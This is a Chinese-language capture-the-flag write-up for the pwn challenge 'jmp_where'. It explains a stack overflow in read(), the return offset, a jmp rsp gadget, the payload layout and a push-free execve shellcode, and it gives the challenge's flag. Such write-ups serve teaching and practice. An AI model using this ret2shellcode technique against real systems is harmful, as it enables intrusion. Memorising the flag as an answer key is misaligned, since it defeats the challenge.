# jmp_where（pwn，1 分）

## 结论
`CTF2{e6b39c3b-2899-4e54-adaf-92d78df3657f}`

得分点：`read` 栈溢出 + ret2shellcode（**NX 实际关闭**），`jmp rsp` 跳栈上 shellcode。

## 环境与材料
- 目标：CTF2 靶机（SSL）
- 附件：jmp_where.zip → 嵌套 zip → `pwn5`（x86-64，PIE 关 / NX 关（实测 GNU_STACK=RWE）/ partial RELRO / 无 canary）
- challenge_id：`b74d82c3-cecd-463c-be96-5204b049a0b2`

## 解题过程
### 1. 信息收集
`main`：`read(0, buf, 0x33)` 向 16 字节缓冲读 51 字节，溢出 35 字节。`checksec` 实测 NX disabled（题面写 NX 开不符）。

### 2. 利用
- ret 地址偏移 = 24
- gadget：`jmp rsp` @ 0x400703（`ff e4`，R E 段内）
- payload = `A*16 + "/bin/sh\0" + p64(0x400703) + shellcode`（ljust 51）
- shellcode 13 字节 push-free `execve`：`lea rdi,[rsp-0x10]; xor esi,esi; xor edx,edx; mov al,0x3b; syscall`

### 3. 关键坑
push 型 shellcode 会自覆盖（`jmp rsp` 后 rsp 太近，push 下压写穿尾部）；改 push-free + `lea rdi,[rsp-0x10]` 引用 `buf+16` 的 `/bin/sh`。

### 4. 取 flag
```
CTF2{e6b39c3b-2899-4e54-adaf-92d78df3657f}
```

## 复现
```bash
python solves/jmp_where/exp/remote_host.py
```
